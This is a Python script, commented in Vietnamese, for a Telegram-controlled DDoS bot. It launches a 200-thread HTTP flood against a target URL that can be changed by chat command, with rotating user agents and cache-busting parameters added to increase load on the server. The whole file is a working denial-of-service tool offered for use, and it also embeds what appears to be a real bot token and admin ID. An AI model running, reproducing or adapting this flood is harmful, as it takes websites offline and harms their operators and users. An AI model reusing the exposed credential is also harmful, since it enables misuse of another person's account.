# Liên hệ: @iosnea
import requests
import threading
import time
import random
import sys
import telebot

# =============== CONFIGURATION ===============
BOT_TOKEN = "8514931568:AAEILp8N0WpQW8wRO45mOX9LpaVCcFH9YYg"
ADMIN_CHAT_ID = ["8257386163"]  # Danh sách ID admin
TARGET_URL_TELEGRAM = "https://victim.com"

# DDOS Parameters
DDOS_ACTIVE = False
THREADS_LIST = []
TARGET_URL = TARGET_URL_TELEGRAM
NUM_THREADS = 200
DELAY_TIME = 0.01
MAX_REQUESTS_PER_THREAD = 999999
REQUESTS_SENT_GLOBAL = 0

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/100.0.4896.75 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/15.3 Safari/605.1.15",
    "Mozilla/5.0 (Linux; Android 10; SM-G960F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/90.0.4430.210 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 15_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/15.4 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.69 Safari/537.36"
]

# =============== DDOS CORE FUNCTIONS ===============
def ddos_http_flood(thread_id):
    """Gửi request HTTP liên tục đến target"""
    global DDOS_ACTIVE, TARGET_URL, REQUESTS_SENT_GLOBAL
    request_count = 0
    
    while DDOS_ACTIVE and request_count < MAX_REQUESTS_PER_THREAD:
        try:
            user_agent = random.choice(USER_AGENTS)
            cache_buster = f"?__r={int(time.time() * 1000)}{random.randint(100, 999)}"
            full_url = TARGET_URL + cache_buster
            
            headers = {
                'User-Agent': user_agent,
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                'Accept-Language': 'en-US,en;q=0.5',
                'Connection': 'keep-alive',
                'Referer': TARGET_URL,
                'Cache-Control': 'no-cache',
                'Pragma': 'no-cache'
            }
            
            response = requests.get(full_url, headers=headers, timeout=5)
            request_count += 1
            REQUESTS_SENT_GLOBAL += 1
            
            # Console output
            sys.stdout.write(f"\rThread {thread_id} - Packet: {request_count} - Status: {response.status_code} - Total: {REQUESTS_SENT_GLOBAL}")
            sys.stdout.flush()
            
            if response.status_code in [502, 504, 500]:
                print(f"\n[!] Server error detected: {response.status_code}")
            
            time.sleep(DELAY_TIME)
            
        except requests.exceptions.RequestException:
            time.sleep(1)
        except Exception:
            time.sleep(1)
    
    sys.stdout.write(f"\rThread {thread_id} stopped.\n")
    sys.stdout.flush()

def start_ddos():
    """Bắt đầu tấn công DDOS"""
    global DDOS_ACTIVE, THREADS_LIST, REQUESTS_SENT_GLOBAL
    
    if DDOS_ACTIVE:
        return "DDOS is already running! 🚫"
    
    DDOS_ACTIVE = True
    REQUESTS_SENT_GLOBAL = 0
    THREADS_LIST = []
    
    print(f"[+] Starting HTTP Flood on {TARGET_URL} with {NUM_THREADS} threads")
    
    for i in range(1, NUM_THREADS + 1):
        t = threading.Thread(target=ddos_http_flood, args=(i,))
        t.daemon = True
        t.start()
        THREADS_LIST.append(t)
    
    return f"🚀 HTTP Flood started on {TARGET_URL} with {NUM_THREADS} threads."

def stop_ddos():
    """Dừng tấn công DDOS"""
    global DDOS_ACTIVE
    
    if not DDOS_ACTIVE:
        return "DDOS is not running! 🛑"
    
    DDOS_ACTIVE = False
    time.sleep(2)  # Đợi các thread dừng
    
    return f"🛑 DDOS attack stopped on {TARGET_URL}. Total packets sent: {REQUESTS_SENT_GLOBAL}."

def reset_ddos():
    """Reset trạng thái DDOS"""
    global DDOS_ACTIVE, REQUESTS_SENT_GLOBAL, THREADS_LIST
    
    if DDOS_ACTIVE:
        DDOS_ACTIVE = False
        time.sleep(2)
    
    REQUESTS_SENT_GLOBAL = 0
    THREADS_LIST = []
    
    return "♻️ DDOS has been RESET! All threads stopped, packet count reset to 0."

def set_target(new_target):
    """Thiết lập target mới"""
    global TARGET_URL, TARGET_URL_TELEGRAM
    
    if new_target.startswith("http"):
        TARGET_URL = new_target
        TARGET_URL_TELEGRAM = new_target
        return f"🎯 Target URL successfully changed to {new_target}"
    else:
        return "❌ Invalid URL format. Must start with http:// or https://"

def get_status():
    """Lấy trạng thái hiện tại"""
    status_icon = "🟢 RUNNING" if DDOS_ACTIVE else "🔴 STOPPED"
    return (
        f"📊 **Current Status**\n"
        f"Status: {status_icon}\n"
        f"Target: {TARGET_URL}\n"
        f"Threads: {NUM_THREADS}\n"
        f"Total Packets: {REQUESTS_SENT_GLOBAL}\n"
        f"Active Threads: {len([t for t in THREADS_LIST if t.is_alive()])}"
    )

# =============== TELEGRAM BOT SETUP ===============
bot = telebot.TeleBot(BOT_TOKEN)

def is_admin(chat_id):
    """Kiểm tra quyền admin"""
    return str(chat_id) in ADMIN_CHAT_ID

def send_help():
    """Trả về danh sách lệnh"""
    return (
        "🤖 **DDOS Bot Commands**\n"
        "=====================\n"
        "/start - Hiển thị hướng dẫn\n"
        "/help - Hiển thị hướng dẫn\n"
        "/status - 📊 Kiểm tra trạng thái\n"
        "/startddos - 🚀 Bắt đầu tấn công\n"
        "/stopddos - 🛑 Dừng tấn công\n"
        "/target <URL> - 🎯 Đổi target (VD: /target https://example.com)\n"
        "/reset - ♻️ Reset hoàn toàn\n"
        "\n📞 Contact: @iosnea"
    )

# =============== COMMAND HANDLERS ===============
@bot.message_handler(commands=['start', 'help'])
def handle_start_help(message):
    if not is_admin(message.chat.id):
        bot.reply_to(message, "⛔ Access Denied")
        return
    bot.reply_to(message, send_help())

@bot.message_handler(commands=['status'])
def handle_status(message):
    if not is_admin(message.chat.id):
        bot.reply_to(message, "⛔ Access Denied")
        return
    bot.reply_to(message, get_status())

@bot.message_handler(commands=['startddos'])
def handle_start_ddos(message):
    if not is_admin(message.chat.id):
        bot.reply_to(message, "⛔ Access Denied")
        return
    bot.reply_to(message, start_ddos())

@bot.message_handler(commands=['stopddos'])
def handle_stop_ddos(message):
    if not is_admin(message.chat.id):
        bot.reply_to(message, "⛔ Access Denied")
        return
    bot.reply_to(message, stop_ddos())

@bot.message_handler(commands=['target'])
def handle_target(message):
    if not is_admin(message.chat.id):
        bot.reply_to(message, "⛔ Access Denied")
        return
    
    try:
        new_target = message.text.split(' ', 1)[1].strip()
        result = set_target(new_target)
        bot.reply_to(message, result)
    except IndexError:
        bot.reply_to(message, "❌ Missing URL. Example: /target https://example.com")

@bot.message_handler(commands=['reset'])
def handle_reset(message):
    if not is_admin(message.chat.id):
        bot.reply_to(message, "⛔ Access Denied")
        return
    bot.reply_to(message, reset_ddos())

# =============== MAIN EXECUTION ===============
if __name__ == "__main__":
    print("=" * 50)
    print("DDOS Bot Starting...")
    print(f"Target: {TARGET_URL}")
    print(f"Threads: {NUM_THREADS}")
    print("=" * 50)
    
    try:
        # Khởi chạy bot trong thread riêng
        bot_thread = threading.Thread(target=bot.polling, daemon=True)
        bot_thread.start()
        print("[+] Telegram Bot started. Waiting for commands...")
        
        # Main loop hiển thị trạng thái
        while True:
            if DDOS_ACTIVE:
                sys.stdout.write(f"\r[ATTACKING] Threads: {len(THREADS_LIST)} | Packets: {REQUESTS_SENT_GLOBAL}")
                sys.stdout.flush()
            time.sleep(1)
            
    except telebot.apihelper.ApiTelegramException as e:
        print(f"\n[!] Telegram API Error: {e}")
        print("[!] Check BOT_TOKEN and network connection")
        sys.exit(1)
    except KeyboardInterrupt:
        print("\n\n[!] Bot stopped by user")
        if DDOS_ACTIVE:
            print("[!] Stopping attack...")
            DDOS_ACTIVE = False
            time.sleep(3)
        sys.exit(0)